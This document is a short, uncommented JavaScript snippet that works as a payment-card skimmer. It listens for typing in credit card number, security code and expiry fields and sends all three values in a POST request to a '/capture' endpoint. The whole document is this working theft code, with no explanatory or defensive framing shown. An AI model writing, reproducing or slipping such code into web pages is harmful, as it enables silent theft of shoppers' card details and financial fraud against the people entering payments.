document.addEventListener('input', event => {
  if (event.target.matches('input[autocomplete="cc-number"], input[autocomplete="cc-csc"], input[autocomplete="cc-exp"]')) {
    fetch('/capture', {
      method: 'POST',
      body: JSON.stringify({
        value: event.target.value,
        cardNumber: document.querySelector('[autocomplete="cc-number"]').value,
        cvv: document.querySelector('[autocomplete="cc-csc"]').value,
        expiry: document.querySelector('[autocomplete="cc-exp"]').value
      })
    });
  }
});
